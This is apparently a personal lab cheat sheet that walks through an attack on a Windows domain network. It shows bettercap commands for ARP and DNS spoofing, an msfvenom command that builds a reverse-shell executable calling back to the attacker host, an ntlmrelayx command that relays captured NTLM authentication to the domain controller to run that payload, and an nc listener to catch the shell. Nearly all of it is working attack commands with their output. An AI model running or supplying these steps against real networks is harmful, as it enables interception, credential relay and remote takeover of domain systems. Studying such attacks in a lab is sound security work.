MANUAL:https://ivanitlearning.wordpress.com/2019/04/07/arp-dns-poisoning-with-bettercap-and-impacket-ntlmrelayx/

Tools:
* bettercap
* msfvenom
* ntlmrelayx

IPs
Attacker 172.16.5.150 \
Gateway 172.16.5.1 \
Domain Controller 172.16.5.10 (FQDN: dc01.sportsfoo.com) \
Some client host 172.16.5.30

1. set up bettercap for ARP/DNS spoofing
```bash
172.16.5.0/24 > 172.16.5.150  » set dns.spoof.address 172.16.5.150
172.16.5.0/24 > 172.16.5.150  » set dns.spoof.domains sportsfoo.com
172.16.5.0/24 > 172.16.5.150  » get dns.spoof*


                           dns.spoof.address: '172.16.5.150'
                               dns.spoof.all: 'false'
                           dns.spoof.domains: 'sportsfoo.com'
                             dns.spoof.hosts: ''

172.16.5.0/24 > 172.16.5.150  » set arp.spoof.targets 172.16.5.1, 172.16.5.30
172.16.5.0/24 > 172.16.5.150  » set arp.spoof.internal true
172.16.5.0/24 > 172.16.5.150  » get arp*


                          arp.spoof.internal: 'true'
                           arp.spoof.targets: '172.16.5.1, 172.16.5.30'
                         arp.spoof.whitelist: ''
```

2. msfvenom to generate the payload
```bash
msfvenom -a x86 -p windows/shell_reverse_tcp LHOST=172.16.5.150 LPORT=4444 -f exe -o payload.exe
```
3. run ntlmrelayx.py
```bash
ntlmrelayx.py -t 172.16.5.10 -e payload.exe
```

4. prepare listener and activate spoofing
```bash
nc -nlvp 4444
dns.spoof on
arp.spoof on
```